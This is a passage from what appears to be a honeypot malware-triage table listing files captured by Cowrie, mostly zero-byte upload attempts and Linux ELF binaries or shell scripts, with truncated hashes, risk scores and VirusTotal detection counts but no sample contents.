| `20261109-040345-27e7ba64863a-0-redir__home__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-040345-27e7ba64863a-0-redir__home__k` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-040345-27e7ba64863a-0-redir__usr__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-040346-27e7ba64863a-0-redir__home__d` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-165619-51c0c30a4d88-0-redir__mnt_main_arm7` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-165646-51c0c30a4d88-0-redir__mnt_7` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__boot__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__dev__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__dev_shm__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__etc__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__home__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__home__k` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__mnt__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__usr__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__var__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__var_run__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-201346-4825ad25369c-0-redir__var_tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__boot__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__dev__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__dev_shm__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__etc__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__home__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__home__k` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__mnt__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__usr__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__var__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__var_run__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-203632-372bc8ada403-0-redir__var_tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__boot__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__dev__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__dev_shm__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__etc__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__home__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__home__k` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__mnt__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__usr__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__var__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__var_run__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261109-224501-d46112a542ed-0-redir__var_tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__boot__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__dev__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__dev_shm__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__etc__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__home__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__home__k` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__mnt__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__usr__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__var__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__var_run__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-043100-8831e91a1437-0-redir__var_tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__boot__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__dev__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__dev_shm__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__etc__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__home__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__home__k` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__mnt__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__usr__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__var__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__var_run__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261110-170207-d5ab2615a19e-0-redir__var_tmp__b` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261117-070122-2beba145e576-0-redir__home_20230724T164419` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261117-070122-2beba145e576-0-redir__home_20600609T164419` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261117-070122-2beba145e576-0-redir__home_MSMQ_poc` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261117-070122-2beba145e576-0-redir__home_uuid_1_00000000_0000_0000_0000_000000000000` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261119-051200-cd2f1c54f08c-0-redir__home_20230724T164419` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261119-051200-cd2f1c54f08c-0-redir__home_20600609T164419` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261119-051200-cd2f1c54f08c-0-redir__home_MSMQ_poc` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261119-051200-cd2f1c54f08c-0-redir__home_uuid_1_00000000_0000_0000_0000_000000000000` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261120-105328_sftp__root__6205809763167097198_sshd` | ELF Binary (Linux executable) (x86-64 64-bit) | `63dd77ad3b416ec0...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `20261122-105356_sftp__root__250747281266903855_sshd` | ELF Binary (Linux executable) (x86-64 64-bit) | `c81b72a01d7d2a0e...` | 46/100 | 🟡 MEDIUM | **42/75** 🔴 |
| `20261124-145823-adfbb1cdc6c6-0-redir__tmp_imds_py` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261126-103138-5cd5e8cf9f92-0-redir__tmp_wh_sh` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261127-224254-7953becb1bff-0-redir__dev__nippon` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261127-224254-7953becb1bff-0-redir__dev_dvrHelper` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261209-174441-0004850159d3-0-redir__etc_systemd_system_bot_service` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20261209-174441-0004850159d3-0-redir__tmp_watchdog_sh` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `20bf791cbff215fbf7a1aa7cc5c50f4ff39f06ae4823e898dc6d885fa4b79b87` | Unknown binary | `20bf791cbff215fb...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `20d4672f40c452d53b41227f669c481703677e302954c52158515f7003d2fb27` | ELF Binary (Linux executable) (ARM 32-bit) | `20d4672f40c452d5...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `21e99667e2f0e73d12aae89f8cabd338426ab1fe4ce828ec93c07de615ef754c` | ELF Binary (Linux executable) (AArch64 64-bit) | `21e99667e2f0e73d...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `24c6257e3d107cee1ab5ad97495bb06298c9ae917d3edfe7435b027609078c4f` | Unknown binary | `24c6257e3d107cee...` | 10/100 | 🟢 LOW | **1/75** 🔴 |
| `25ab82b4c64b0cb8e7d7ca400f593943e3e6eb7a9be5830e5e40c42588aec2ac` | Unknown binary | `25ab82b4c64b0cb8...` | 0/100 | 🟢 LOW | Not in VT |
| `27d205dc183ea2fad0e55e10b206404be20908e39a74569ff99182d7326ed9c0` | ELF Binary (Linux executable) (x86-64 64-bit) | `27d205dc183ea2fa...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `281b6748325cd5ae11a81ab0177f800d37dc709ed1348baa3e15a39d4fd81fc0` | Shell Script | `281b6748325cd5ae...` | 74/100 | 🔴 HIGH | **10/73** 🔴 |
| `287962211de7bcadb39f7576732438b43ee6aab420ec23c29a9d12a8151a547f` | ELF Binary (Linux executable) (x86 32-bit) | `287962211de7bcad...` | 45/100 | 🟡 MEDIUM | **38/74** 🔴 |
| `289fd4a7a10aaf8aa313ab80cc170018fc662d0a7d034a3b92b9d3d3945b0736` | ELF Binary (Linux executable) (x86-64 64-bit) | `289fd4a7a10aaf8a...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `2923ea4ee6579db31e6fb4e28c12b39785ed25d8a5994a7c8f3de199f7933f9a` | Shell Script | `2923ea4ee6579db3...` | 61/100 | 🟡 MEDIUM | **28/75** 🔴 |
| `2a39d592018600e4b3db2caed6cdaa8c651d3dacbebf8ac1f0960e493843c435` | ELF Binary (Linux executable) (x86-64 64-bit) | `2a39d592018600e4...` | 46/100 | 🟡 MEDIUM | **42/75** 🔴 |
| `2ac2e964c4d28cb46f1c219fe8c2a43895cf28c653e5fb236fad0c88911f7fd8` | Shell Script | `2ac2e964c4d28cb4...` | 55/100 | 🟡 MEDIUM | **12/72** 🔴 |
| `2bc4637dff3dadfbc9a6117d2cc5de6115ca287ba5ded3373ebae9e75cb35713` | Unknown binary | `2bc4637dff3dadfb...` | 0/100 | 🟢 LOW | Not in VT |
| `2bd2ab1d4b75aa2b4eed1af697188b8bce35a882faf4335cb4fafc2847197995` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `2bd2ab1d4b75aa2b...` | 50/100 | 🟡 MEDIUM | **27/75** 🔴 |
| `2c11e0112a88768036cb6dd4e0a6a77af2969f7132b69aa147862496dcb39fbe` | ELF Binary (Linux executable) (x86-64 64-bit) | `2c11e0112a887680...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `2ce942487b7c5cabed6f9a383133af635b8b10921c08f0ce518cad47df914af6` | Shell Script | `2ce942487b7c5cab...` | 71/100 | 🔴 HIGH | **4/74** 🔴 |
| `2f206563640dd66a743ffd493ce0e3c31a8fc5a24b9f5d2b540fc22d45c13d66` | ELF Binary (Linux executable) (x86 32-bit) | `2f206563640dd66a...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `30201674d6926d471a4039f9968be90f27a30f64097eca078f2a8ff320d7f0a7` | Bash Script | `30201674d6926d47...` | 63/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `30e0cb05a8c207c4084adaeb2906cbb8119b3d638999a73d4635e333e09cc0f6` | ELF Binary (Linux executable) (ARM 32-bit) | `30e0cb05a8c207c4...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `31384110975802292bbfa8301113a4bb857cc1acb8b820e5459eab283646d79a` | ELF Binary (Linux executable) (x86-64 64-bit) | `3138411097580229...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `31d4181843b1ed10a7e7cb3f108f6d6c50a7a4452ee52ddacabe8ca77260615e` | Bash Script | `31d4181843b1ed10...` | 56/100 | 🟡 MEDIUM | **16/75** 🔴 |
| `32995ee3a0858c8c7f5594aa1bb4d38de616d66d60b920c5ffefe9bb41fccf38` | Unknown binary | `32995ee3a0858c8c...` | 18/100 | 🟢 LOW | **21/75** 🔴 |
| `3552f719a379865960a169e2dacea968f4e8f46bd31907f2f89df431d09d9d9e` | ELF Binary (Linux executable) (x86-64 64-bit) | `3552f719a3798659...` | 46/100 | 🟡 MEDIUM | **41/75** 🔴 |
| `3625cfdcd6d434bfa672753ef4b197df8a01388d220bafc9edfa2d0d29c7fcef` | ELF Binary (Linux executable) (x86-64 64-bit) | `3625cfdcd6d434bf...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `3625d068896953595e75df328676a08bc071977ac1ff95d44b745bbcb7018c6f` | ELF Binary (Linux executable) (ARM 32-bit) | `3625d06889695359...` | 44/100 | 🟡 MEDIUM | **35/74** 🔴 |
| `3644ec3990ecae5fd2187e5bf75c9e30e970c2fb232d5c0114350802b8661231` | Unknown binary | `3644ec3990ecae5f...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `364f6761862e789ae340cf92caca2f55bb3130846071546d717dc93173526242` | Bash Script | `364f6761862e789a...` | 58/100 | 🟡 MEDIUM | **21/75** 🔴 |
| `36e70b9c5271aefeb3e4b4bc0eff8e81683f0ddfea4deed55dbc4cc0567ca179` | ELF Binary (Linux executable) (x86-64 64-bit) | `36e70b9c5271aefe...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `36fc4d5ed8fa4c31a5f17aba983958388fae85a9c03dbc1b43011ff77185f522` | ELF Binary (Linux executable) (x86-64 64-bit) | `36fc4d5ed8fa4c31...` | 42/100 | 🟡 MEDIUM | **31/75** 🔴 |
| `378d2c4805956c99701a68bc06c815ca60cd73d0bf2c675a1090ecfea1aa5156` | ELF Binary (Linux executable) (ARM 32-bit) | `378d2c4805956c99...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `382cabe7fb30d763748a2dcdc4629a46e10d5b8ac0303987293f55c6f3b339e7` | Unknown binary | `382cabe7fb30d763...` | 0/100 | 🟢 LOW | Not in VT |
| `387d6d1bc5b00c60c64528c6b0ceb34fa7c4a83f6b8cf95f0526adb5cc57389d` | ELF Binary (Linux executable) (ARM 32-bit) | `387d6d1bc5b00c60...` | 87/100 | 🔴 HIGH | **43/75** 🔴 |
| `3910f46fe809d723d169b5723e0724dba7aed441a065b53b98e2f1b0a9736569` | ELF Binary (Linux executable) (MIPS 32-bit) | `3910f46fe809d723...` | 65/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `3968de7168701c8663bc5ff32768a83db435de79b1d08c12a05d423b3d108c61` | ELF Binary (Linux executable) (AArch64 64-bit) | `3968de7168701c86...` | 33/100 | 🟢 LOW | **9/74** 🔴 |
| `39be6853a8204ce6455a373a6ffb4cb4672d4a62d90be69f7d6eeb66cda10b96` | Shell Script | `39be6853a8204ce6...` | 62/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `3a42077b7e8c3832e7aa7a3ae3f41adbeb28ad7a5d4711af4ed92440f7965145` | Unknown binary | `3a42077b7e8c3832...` | 0/100 | 🟢 LOW | Not in VT |
| `3a713c5ce832c00a959f2603dd757e453c5b4b01b3d2f528ee4636db8c012777` | ELF Binary (Linux executable) (AArch64 64-bit) | `3a713c5ce832c00a...` | 40/100 | 🟡 MEDIUM | **26/75** 🔴 |
| `3ad4623159f9ed44faf44b3881af95d4f363d76416958a6529bda733faff96da` | ELF Binary (Linux executable) (MIPS 32-bit) | `3ad4623159f9ed44...` | 30/100 | 🟢 LOW | Not in VT |
| `3ad48bae18b7ea8e7ffe3608b6eeaa4673b6ff47e9e6a21def774eecba66364a` | ELF Binary (Linux executable) (x86 32-bit) | `3ad48bae18b7ea8e...` | 86/100 | 🔴 HIGH | **40/74** 🔴 |
| `3d45b21019c355301c08b9670ccbc5c2b5df4ca9c1ead11e49229eb2737bd4bc` | Unknown binary | `3d45b21019c35530...` | 0/100 | 🟢 LOW | Not in VT |
| `3dafebce7434991783231e900ba15d6e07dcc289b5cdcd1591917e1b1f5c7271` | Bash Script | `3dafebce74349917...` | 59/100 | 🟡 MEDIUM | **23/75** 🔴 |
| `3e5586f6993bed97ae83472729a872385ddfde061e3c9eed7fbdeb401b738fde` | ELF Binary (Linux executable) (ARM 32-bit) | `3e5586f6993bed97...` | 85/100 | 🔴 HIGH | **39/75** 🔴 |
| `3e724458a4b817aad81a70746f397fc4830da3ab02d465f53dcf8e6af9a8391e` | ELF Binary (Linux executable) (ARM 32-bit) | `3e724458a4b817aa...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `3eab3901798ec748895b2dca4b8762aec553d2966112999c60061d4599b599a0` | ELF Binary (Linux executable) (x86 32-bit) | `3eab3901798ec748...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `3f17516cc8a591208afb7c49e156643dee6428a238b1d50a7be0443f4a866d24` | Shell Script | `3f17516cc8a59120...` | 71/100 | 🔴 HIGH | **3/75** 🔴 |
| `3f3a11bafabb1a35db913cfe51995f2e357d049e268860175876ae5a93d23892` | Bash Script | `3f3a11bafabb1a35...` | 69/100 | 🟡 MEDIUM | **23/75** 🔴 |
| `3f3bf218089d1488617d37f8a5116bb2791eb39ce06a1b5bc9a4cdfe5e94dd39` | ELF Binary (Linux executable) (RISC-V 64-bit) | `3f3bf218089d1488...` | 43/100 | 🟡 MEDIUM | **34/74** 🔴 |
| `3fec53dd698970ed0dec1ce1557818403acc6e0044df1a0f424f14fc45e7fe23` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `3fec53dd698970ed...` | 86/100 | 🔴 HIGH | **39/73** 🔴 |
| `4079145398fad617557fdc44e63c49edbaeafb3744f1804aec0e430214e397b8` | ELF Binary (Linux executable) (ARM 32-bit) | `4079145398fad617...` | 84/100 | 🔴 HIGH | **36/75** 🔴 |
| `40db9279ba409757c074048529be5bf8f141fa022489a965792e7f7de2223b78` | ELF Binary (Linux executable) (ARM 32-bit) | `40db9279ba409757...` | 64/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `417e065ee49c19c83c0e9cd99b702efde39d77b6c02d56b69a6c56b93d275ff3` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `417e065ee49c19c8...` | 54/100 | 🟡 MEDIUM | **35/74** 🔴 |
| `42390022ffee42dc52a3e497721342ee32cd5b3fe8d5af54709deb1eeca89151` | Unknown binary | `42390022ffee42dc...` | 55/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `434b4bd4fa61e03e74cb82fbeaa2e75b80c0bfb42a7ef916a71375267cd6a5c2` | ELF Binary (Linux executable) (x86-64 64-bit) | `434b4bd4fa61e03e...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `44272f1f153709662b3b973e7b4a601df852e7eae3dd9a22661860394889b1eb` | ELF Binary (Linux executable) (x86 32-bit) | `44272f1f15370966...` | 38/100 | 🟢 LOW | **22/75** 🔴 |
| `44689d3e1a7f460db2ecc14351c171f4910721257f83024c63cbc07f4e2b977c` | ELF Binary (Linux executable) (x86-64 64-bit) | `44689d3e1a7f460d...` | 41/100 | 🟡 MEDIUM | **29/75** 🔴 |
| `4481c88954298a5e5e0f0d70cd011644e8442e1aeb0ce42cc3c8b4d51a637f02` | ELF Binary (Linux executable) (ARM 32-bit) | `4481c88954298a5e...` | 51/100 | 🟡 MEDIUM | **28/75** 🔴 |
| `44fcd7a6a61dd418b64fd2fa3e0048d139740bf74a77d261a6900e24609e83f6` | ELF Binary (Linux executable) (x86 32-bit) | `44fcd7a6a61dd418...` | 40/100 | 🟡 MEDIUM | **25/75** 🔴 |
| `45075a965b00a8f0248dd4f40ea3621d58cefad5329ac86bf42caacc95729090` | ELF Binary (Linux executable) (ARM 32-bit) | `45075a965b00a8f0...` | 56/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `458d7842b8088eef0dfcfb7b03c3f796e0b774cd970c6799dcb140dedb1e5756` | ELF Binary (Linux executable) (x86-64 64-bit) | `458d7842b8088eef...` | 30/100 | 🟢 LOW | Not in VT |
| `46c10cf65045f2aef700bac3f5deb50470b24fb017995bc977185fc100bbdaf7` | ELF Binary (Linux executable) (ARM 32-bit) | `46c10cf65045f2ae...` | 42/100 | 🟡 MEDIUM | **31/75** 🔴 |
| `46e6ed3b45fdf4a7a94e0249204453a6f83fdc10eae6828f053477aec2a2032c` | Unknown binary | `46e6ed3b45fdf4a7...` | 0/100 | 🟢 LOW | 0/75 ✅ |
